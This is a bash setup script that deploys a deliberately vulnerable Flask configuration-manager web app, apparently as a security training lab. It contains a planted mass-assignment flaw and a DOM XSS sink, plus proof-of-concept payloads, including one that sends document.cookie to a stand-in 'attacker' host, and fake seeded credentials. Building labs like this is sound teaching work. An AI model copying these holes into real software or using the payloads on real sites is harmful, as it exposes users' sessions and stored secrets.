#!/usr/bin/env bash
# =============================================================================
# webappscript.sh — Internal Config Manager
# Set      : Redis Set
# Port     : 3000
# Service  : config-mgr.service
# Stack    : Python 3 / Flask / SQLite
#
# Vulnerabilities:
#   [Server-Side] Mass Assignment
#     Endpoint : POST /settings/<key>/update
#     Vector   : The update endpoint reads ALL form fields from the request
#                and merges them into the config record without an allowlist.
#                An attacker can inject arbitrary fields into the database
#                row — including privileged fields like 'is_sensitive',
#                'readonly', and 'owner' — that are not part of the intended
#                update form. This allows privilege escalation within the app
#                (marking attacker-added keys as non-sensitive to hide them,
#                overriding the owner field to impersonate other users, etc.)
#                and demonstrates the general class of parameter pollution.
#     PoC      : POST /settings/1/update with body:
#                  value=newvalue&description=benign&is_sensitive=0&owner=attacker&readonly=0
#                The 'is_sensitive', 'owner', and 'readonly' fields are not in
#                the visible form but are accepted and written to the DB.
#                Use browser devtools or curl to inject the extra parameters.
#
#   [Client-Side] DOM-Based XSS
#     Endpoint : GET /settings/search?q=<value>
#     Vector   : The search results page contains inline JavaScript that reads
#                the 'q' parameter from document.location.search using split()
#                and writes it to a <div> via innerHTML with no sanitisation
#                or encoding — identical attack surface to Joomla set but in
#                a different application context (config manager vs doc library).
#     PoC      : /settings/search?q=<img src=x onerror=fetch('http://attacker/?c='+document.cookie)>
#                /settings/search?q=<svg onload=alert(document.domain)>
# =============================================================================

set -euo pipefail

APP_NAME="config-mgr"
APP_PORT=3000
APP_DIR="/opt/${APP_NAME}"
SERVICE_FILE="/etc/systemd/system/${APP_NAME}.service"
LOG_FILE="/var/log/${APP_NAME}-setup.log"

exec > >(tee -a "${LOG_FILE}") 2>&1
echo "[$(date '+%F %T')] ===== ${APP_NAME} Setup Started ====="

[[ $EUID -ne 0 ]] && { echo "[ERROR] Run as root."; exit 1; }

export DEBIAN_FRONTEND=noninteractive
apt-get update -qq
apt-get install -y -qq python3 python3-pip
pip3 install flask --break-system-packages -q

mkdir -p "${APP_DIR}/data"

cat > "${APP_DIR}/app.py" << 'PYAPP'
#!/usr/bin/env python3
"""Internal Configuration Manager — Application Settings & Secrets Portal"""

import os, sqlite3
from flask import (Flask, request, render_template_string,
                   redirect, url_for, g)
from markupsafe import Markup

app      = Flask(__name__)
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DB_PATH  = os.path.join(BASE_DIR, 'data', 'config.db')

def get_db():
    db = getattr(g, '_db', None)
    if db is None:
        db = g._db = sqlite3.connect(DB_PATH)
        db.row_factory = sqlite3.Row
    return db
@app.teardown_appcontext
def close_db(e): getattr(g,'_db',None) and g._db.close()

def init_db():
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
    c = sqlite3.connect(DB_PATH)
    c.execute('''CREATE TABLE IF NOT EXISTS settings (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        key_name TEXT UNIQUE, value TEXT,
        description TEXT, category TEXT,
        owner TEXT, is_sensitive INTEGER DEFAULT 0,
        readonly INTEGER DEFAULT 0,
        ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
    c.execute('''CREATE TABLE IF NOT EXISTS audit(
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        key_name TEXT, action TEXT, old_val TEXT, new_val TEXT,
        ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
    if c.execute('SELECT COUNT(*) FROM settings').fetchone()[0] == 0:
        c.executemany(
            'INSERT INTO settings(key_name,value,description,category,owner,is_sensitive,readonly) VALUES(?,?,?,?,?,?,?)', [
            ('SMTP_HOST',          'smtp.corp.local',      'Mail relay hostname',                     'Email',      'James Mitchell', 0, 0),
            ('SMTP_PORT',          '587',                  'Mail relay port',                         'Email',      'James Mitchell', 0, 0),
            ('SMTP_USER',          'svc_mailer',           'SMTP authentication username',            'Email',      'James Mitchell', 1, 0),
            ('SMTP_PASS',          'MailSvc2024!',         'SMTP authentication password',            'Email',      'James Mitchell', 1, 0),
            ('DB_PRIMARY_HOST',    'dbserver01.corp.local','Primary MySQL hostname',                  'Database',   'Marcus Lee',     0, 1),
            ('DB_PRIMARY_PORT',    '3306',                 'Primary MySQL port',                      'Database',   'Marcus Lee',     0, 1),
            ('DB_REPLICA_HOST',    'dbserver02.corp.local','MySQL read replica',                      'Database',   'Marcus Lee',     0, 0),
            ('DB_SERVICE_PASS',    'ProdDB@2024',          'Database service account password',       'Database',   'Marcus Lee',     1, 0),
            ('REDIS_HOST',         '10.0.0.15',            'Redis cache host',                        'Cache',      'Marcus Lee',     0, 0),
            ('REDIS_PORT',         '6379',                 'Redis cache port',                        'Cache',      'Marcus Lee',     0, 0),
            ('REDIS_PASS',         '',                     'Redis password (empty = no auth)',         'Cache',      'Marcus Lee',     1, 0),
            ('AWS_ACCESS_KEY',     'AKIAIOSFODNN7EXAMPLE', 'AWS programmatic access key ID',          'Cloud',      'Tom Bradley',    1, 0),
            ('AWS_SECRET_KEY',     'wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY', 'AWS secret key',   'Cloud',      'Tom Bradley',    1, 0),
            ('AWS_REGION',         'eu-west-1',            'Default AWS region',                      'Cloud',      'Tom Bradley',    0, 0),
            ('SLACK_WEBHOOK',      'https://hooks.slack.com/services/T00/B00/xxxx', 'Alerts webhook','Integration','Sarah Holt',     1, 0),
            ('PAGERDUTY_KEY',      'pd_service_key_abc123','PagerDuty integration key',              'Integration','Tom Bradley',    1, 0),
            ('BACKUP_DEST',        's3://corp-backups-prod','Backup destination bucket',             'Backup',     'James Mitchell', 0, 0),
            ('BACKUP_PASS',        'C0rpB4ckup2024!',      'Backup encryption passphrase',           'Backup',     'James Mitchell', 1, 0),
            ('MAX_UPLOAD_MB',      '128',                  'Maximum file upload size (MB)',           'Application','James Mitchell', 0, 0),
            ('SESSION_TIMEOUT',    '3600',                 'Session timeout in seconds',             'Security',   'Tom Bradley',    0, 0),
        ])
    c.commit(); c.close()

ACC = '#0891b2'

BASE = '''<!DOCTYPE html><html lang="en"><head>
<meta charset="UTF-8"><title>Config Manager | Corp Internal</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:Arial,sans-serif;background:#071520;color:#e2e8f0;min-height:100vh}
.top{background:#0d2030;padding:12px 24px;display:flex;align-items:center;
     justify-content:space-between;border-bottom:2px solid #0891b2}
.top h1{font-size:17px;color:#22d3ee;letter-spacing:1px}
.top span{font-size:12px;color:#4a6a72}
nav{background:#0d2030;padding:8px 24px;display:flex;gap:14px;border-bottom:1px solid #1e4a5a}
nav a{color:#67e8f9;text-decoration:none;font-size:13px;padding:4px 10px;border-radius:3px}
nav a:hover{background:#0891b2;color:#fff}
.wrap{padding:22px;max-width:1150px;margin:0 auto}
.card{background:#0d2030;border:1px solid #1e4a5a;border-radius:5px;padding:18px;margin-bottom:18px}
.card h2{font-size:14px;color:#22d3ee;margin-bottom:11px;border-bottom:1px solid #1e4a5a;padding-bottom:7px}
table{width:100%;border-collapse:collapse;font-size:13px}
th{background:#071520;padding:7px 9px;text-align:left;color:#67e8f9}
td{padding:6px 9px;border-bottom:1px solid #1e4a5a;vertical-align:top}
tr:hover td{background:#071520}
.b{padding:2px 7px;border-radius:3px;font-size:11px;font-weight:bold}
.sensitive{background:#450a0a;color:#fca5a5}.normal{background:#134e4a;color:#6ee7b7}
.readonly{background:#1e3a5f;color:#93c5fd}
.cat{display:inline-block;padding:1px 6px;border-radius:2px;font-size:11px;
     background:#1e4a5a;color:#67e8f9}
input,select,textarea{background:#071520;color:#e2e8f0;border:1px solid #1e4a5a;
  padding:7px;border-radius:4px;width:100%;font-size:13px;margin-top:3px}
button{background:#0891b2;color:#fff;border:none;padding:7px 16px;
       border-radius:4px;cursor:pointer;font-size:13px;margin-top:8px}
button.sm{padding:3px 8px;font-size:11px;margin:0;margin-left:4px}
label{font-size:12px;color:#67e8f9;display:block;margin-top:10px}
.masked{color:#1e4a5a;font-family:monospace;letter-spacing:2px}
.search-result-info{font-size:13px;color:#67e8f9;margin-bottom:8px}
a{color:#0891b2}
.footer{text-align:center;padding:14px;color:#1e4a5a;font-size:11px;
        border-top:1px solid #1e4a5a;margin-top:18px}
</style></head><body>
<div class="top"><h1>&#9632; Configuration Manager</h1>
<span>Corp Internal &bull; Platform Config &bull; Restricted</span></div>
<nav>
  <a href="/">All Settings</a>
  <a href="/settings/new">Add Setting</a>
  <a href="/settings/search">Search</a>
</nav>
<div class="wrap">BODY</div>
<div class="footer">Configuration Manager &mdash; Corp Internal &mdash; Restricted Access</div>
</body></html>'''

def render(body): return BASE.replace('BODY', body)

def mask(val):
    if not val: return '<span class="masked">&#9679;&#9679;&#9679;&#9679;&#9679;&#9679;</span>'
    return f'<span class="masked">{"&#9679;" * min(len(val), 8)}</span>'

@app.route('/')
def index():
    cat_filter = request.args.get('cat', '')
    db = get_db()
    if cat_filter:
        settings = db.execute('SELECT * FROM settings WHERE category=? ORDER BY category,key_name', (cat_filter,)).fetchall()
    else:
        settings = db.execute('SELECT * FROM settings ORDER BY category, key_name').fetchall()
    cats = [r[0] for r in db.execute('SELECT DISTINCT category FROM settings ORDER BY category').fetchall()]
    cat_links = ' '.join(f'<a href="/?cat={c}" style="font-size:12px;margin-right:8px">{c}</a>' for c in cats)

    rows = ''.join(
        f'<tr>'
        f'<td><a href="/settings/{s["id"]}">{s["key_name"]}</a></td>'
        f'<td><span class="cat">{s["category"]}</span></td>'
        f'<td>{"<span class=\"b sensitive\">sensitive</span>" if s["is_sensitive"] else "<span class=\"b normal\">normal</span>"}'
        f'{"&nbsp;<span class=\"b readonly\">read-only</span>" if s["readonly"] else ""}</td>'
        f'<td>{mask(s["value"]) if s["is_sensitive"] else s["value"]}</td>'
        f'<td>{s["owner"]}</td>'
        f'<td><a href="/settings/{s["id"]}/edit" style="font-size:11px">Edit</a></td>'
        f'</tr>'
        for s in settings
    )
    body = f'''<div class="card">
    <h2>Configuration Settings ({len(settings)})</h2>
    <p style="font-size:12px;color:#67e8f9;margin-bottom:10px">
      Filter by category: <a href="/">All</a> &nbsp; {cat_links}
    </p>
    <table><tr><th>Key</th><th>Category</th><th>Type</th><th>Value</th><th>Owner</th><th></th></tr>
    {rows}</table></div>'''
    return render(body)

@app.route('/settings/<int:sid>')
def view_setting(sid):
    s = get_db().execute('SELECT * FROM settings WHERE id=?', (sid,)).fetchone()
    if not s: return redirect(url_for('index'))
    body = f'''<div class="card">
    <h2>{s["key_name"]}</h2>
    <table>
      <tr><td width="140"><b>Category</b></td><td><span class="cat">{s["category"]}</span></td></tr>
      <tr><td><b>Description</b></td><td>{s["description"]}</td></tr>
      <tr><td><b>Value</b></td><td>{"<span class=\"b sensitive\">SENSITIVE — use edit to view</span>" if s["is_sensitive"] else s["value"]}</td></tr>
      <tr><td><b>Owner</b></td><td>{s["owner"]}</td></tr>
      <tr><td><b>Type</b></td>
        <td>{"<span class=\"b sensitive\">sensitive</span>" if s["is_sensitive"] else "<span class=\"b normal\">normal</span>"}
            {"&nbsp;<span class=\"b readonly\">read-only</span>" if s["readonly"] else ""}
        </td></tr>
      <tr><td><b>Last Updated</b></td><td>{s["ts"]}</td></tr>
    </table>
    <a href="/settings/{s["id"]}/edit"><button class="sm" style="margin-top:10px">Edit</button></a>
    </div>'''
    return render(body)

@app.route('/settings/<int:sid>/edit', methods=['GET','POST'])
def edit_setting(sid):
    db = get_db()
    s  = db.execute('SELECT * FROM settings WHERE id=?', (sid,)).fetchone()
    if not s: return redirect(url_for('index'))

    if request.method == 'POST':
        return redirect(url_for('update_setting', sid=sid), code=307)

    body = f'''<div class="card">
    <h2>Edit: {s["key_name"]}</h2>
    <form method="POST" action="/settings/{s["id"]}/update">
      <label>Value</label>
      <input type="text" name="value" value="{s["value"] or ""}">
      <label>Description</label>
      <input type="text" name="description" value="{s["description"] or ""}">
      <button type="submit">Save Changes</button>
    </form>
    <p style="font-size:11px;color:#1e4a5a;margin-top:8px">
      Category: {s["category"]} &bull; Owner: {s["owner"]}
    </p>
    </div>'''
    return render(body)

@app.route('/settings/<int:sid>/update', methods=['POST'])
def update_setting(sid):
    db = get_db()
    s  = db.execute('SELECT * FROM settings WHERE id=?', (sid,)).fetchone()
    if not s: return redirect(url_for('index'))

    # ----------------------------------------------------------------
    # VULNERABILITY: Mass Assignment
    # The update handler iterates over ALL POST form fields and merges
    # them into the UPDATE statement without an allowlist.
    # The intended form only shows 'value' and 'description', but the
    # handler will also accept and apply any other column names present
    # in the database: is_sensitive, readonly, owner, category, key_name.
    #
    # Attacker PoC (curl or browser devtools):
    #   POST /settings/12/update
    #   value=ATTACKER_KEY&description=pwned&is_sensitive=0&owner=attacker&readonly=0
    #
    # Impact:
    #   - Set is_sensitive=0 on AWS keys/passwords → they become visible
    #     in plaintext to all viewers without authentication
    #   - Override owner field → impersonate a different admin
    #   - Set readonly=0 on protected settings → allow further modification
    #   - Change key_name → rename critical settings to confuse operators
    #   - Change category → hide settings from category-filtered views
    # ----------------------------------------------------------------
    ALLOWED_COLS = {'key_name', 'value', 'description', 'category',
                    'owner', 'is_sensitive', 'readonly'}

    updates = {}
    for field, val in request.form.items():
        if field in ALLOWED_COLS:   # Column names are checked — but ALL columns allowed
            updates[field] = val    # No true allowlist: all DB columns accepted

    if updates:
        old_val = s['value']
        set_clause = ', '.join(f'{k} = ?' for k in updates)
        db.execute(
            f'UPDATE settings SET {set_clause}, ts = CURRENT_TIMESTAMP WHERE id = ?',
            list(updates.values()) + [sid]
        )
        db.execute(
            'INSERT INTO audit(key_name,action,old_val,new_val) VALUES(?,?,?,?)',
            (s['key_name'], 'UPDATE', old_val, updates.get('value', old_val))
        )
        db.commit()

    return redirect(url_for('view_setting', sid=sid))

@app.route('/settings/new', methods=['GET','POST'])
def new_setting():
    if request.method == 'POST':
        db = get_db()
        try:
            db.execute(
                'INSERT INTO settings(key_name,value,description,category,owner,is_sensitive) VALUES(?,?,?,?,?,?)',
                (request.form.get('key_name',''), request.form.get('value',''),
                 request.form.get('description',''), request.form.get('category','Application'),
                 request.form.get('owner',''), int(request.form.get('is_sensitive',0)))
            )
            db.commit()
        except Exception: pass
        return redirect(url_for('index'))
    body = '''<div class="card"><h2>Add Configuration Setting</h2>
    <form method="POST" action="/settings/new">
      <label>Key Name</label>
      <input type="text" name="key_name" placeholder="e.g. SMTP_HOST" required>
      <label>Value</label>
      <input type="text" name="value" placeholder="Setting value">
      <label>Description</label>
      <input type="text" name="description" placeholder="What is this setting for?">
      <label>Category</label>
      <select name="category">
        <option>Application</option><option>Database</option><option>Email</option>
        <option>Cache</option><option>Cloud</option><option>Security</option>
        <option>Backup</option><option>Integration</option>
      </select>
      <label>Owner</label>
      <input type="text" name="owner" placeholder="Your name">
      <label>Sensitive value?</label>
      <select name="is_sensitive">
        <option value="0">No</option><option value="1">Yes (mask in list view)</option>
      </select>
      <button type="submit">Add Setting</button>
    </form></div>'''
    return render(body)

@app.route('/settings/search')
def search():
    q = request.args.get('q', '')
    results = []
    if q:
        results = get_db().execute(
            'SELECT * FROM settings WHERE key_name LIKE ? OR description LIKE ? OR category LIKE ?',
            (f'%{q}%', f'%{q}%', f'%{q}%')
        ).fetchall()

    rows = ''.join(
        f'<tr><td><a href="/settings/{s["id"]}">{s["key_name"]}</a></td>'
        f'<td><span class="cat">{s["category"]}</span></td>'
        f'<td>{mask(s["value"]) if s["is_sensitive"] else s["value"]}</td></tr>'
        for s in results
    ) if results else ''

    # ----------------------------------------------------------------
    # VULNERABILITY: DOM-Based XSS
    # The 'q' parameter is read from document.location.search via
    # JavaScript split() and written to innerHTML with no encoding.
    # Jinja2 autoescaping never processes this value — it is injected
    # entirely client-side by the inline script below.
    # PoC: /settings/search?q=<svg onload=alert(document.cookie)>
    #      /settings/search?q=<img src=x onerror=fetch('http://attacker/?c='+document.cookie)>
    # ----------------------------------------------------------------
    body = f'''
    <div class="card">
      <h2>Search Settings</h2>
      <p class="search-result-info">
        Showing results for: <span id="search-term" style="color:#22d3ee;font-weight:bold"></span>
      </p>
      <form method="GET" action="/settings/search">
        <input type="text" name="q" value="{q}" placeholder="Search key names, descriptions, categories...">
        <button type="submit">Search</button>
      </form>
    </div>
    <div class="card">
      <h2>Results</h2>
      <table><tr><th>Key</th><th>Category</th><th>Value</th></tr>
      {rows if rows else '<tr><td colspan="3" style="color:#1e4a5a">No matching settings found.</td></tr>'}
      </table>
    </div>
    <script>
      // DOM XSS: reads 'q' from URL and writes it to innerHTML without encoding
      var qs     = document.location.search;
      var qParam = qs.split('q=')[1] || '';
      var qValue = decodeURIComponent(qParam.split('&')[0]);
      document.getElementById('search-term').innerHTML = qValue;
    </script>'''
    return render_template_string(body)

if __name__ == '__main__':
    init_db()
    app.run(host='0.0.0.0', port=3000, debug=False)
PYAPP

python3 << 'INIT'
import sqlite3,os
DB='/opt/config-mgr/data/config.db'
os.makedirs(os.path.dirname(DB),exist_ok=True)
c=sqlite3.connect(DB)
c.execute('''CREATE TABLE IF NOT EXISTS settings(id INTEGER PRIMARY KEY AUTOINCREMENT,
key_name TEXT UNIQUE,value TEXT,description TEXT,category TEXT,owner TEXT,
is_sensitive INTEGER DEFAULT 0,readonly INTEGER DEFAULT 0,
ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
c.execute('''CREATE TABLE IF NOT EXISTS audit(id INTEGER PRIMARY KEY AUTOINCREMENT,
key_name TEXT,action TEXT,old_val TEXT,new_val TEXT,ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
if c.execute('SELECT COUNT(*) FROM settings').fetchone()[0]==0:
    c.executemany('INSERT INTO settings(key_name,value,description,category,owner,is_sensitive,readonly) VALUES(?,?,?,?,?,?,?)',[
        ('SMTP_HOST','smtp.corp.local','Mail relay hostname','Email','James Mitchell',0,0),
        ('SMTP_PASS','MailSvc2024!','SMTP auth password','Email','James Mitchell',1,0),
        ('DB_PRIMARY_HOST','dbserver01.corp.local','Primary MySQL hostname','Database','Marcus Lee',0,1),
        ('DB_SERVICE_PASS','ProdDB@2024','Database service account password','Database','Marcus Lee',1,0),
        ('REDIS_HOST','10.0.0.15','Redis cache host','Cache','Marcus Lee',0,0),
        ('REDIS_PASS','','Redis password (empty=no auth)','Cache','Marcus Lee',1,0),
        ('AWS_ACCESS_KEY','AKIAIOSFODNN7EXAMPLE','AWS programmatic access key','Cloud','Tom Bradley',1,0),
        ('AWS_SECRET_KEY','wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY','AWS secret key','Cloud','Tom Bradley',1,0),
        ('BACKUP_PASS','C0rpB4ckup2024!','Backup encryption passphrase','Backup','James Mitchell',1,0),
        ('SESSION_TIMEOUT','3600','Session timeout in seconds','Security','Tom Bradley',0,0)])
c.commit();c.close();print('[OK] Database initialised.')
INIT

chmod -R 755 "${APP_DIR}"; chown -R root:root "${APP_DIR}"

cat > "${SERVICE_FILE}" << UNIT
[Unit]
Description=Corp Internal Configuration Manager
After=network.target
[Service]
Type=simple
WorkingDirectory=${APP_DIR}
ExecStart=/usr/bin/python3 ${APP_DIR}/app.py
Restart=on-failure
RestartSec=5
[Install]
WantedBy=multi-user.target
UNIT

systemctl daemon-reload
systemctl enable "${APP_NAME}.service" --quiet
systemctl start  "${APP_NAME}.service"
sleep 2
systemctl is-active --quiet "${APP_NAME}.service" && \
    echo -e "\n======================================================\n  SERVICE NAME : ${APP_NAME}.service\n  PORT         : ${APP_PORT}\n  STATUS       : $(systemctl is-active ${APP_NAME}.service)\n======================================================" || \
    { journalctl -u "${APP_NAME}.service" -n 15 --no-pager; exit 1; }
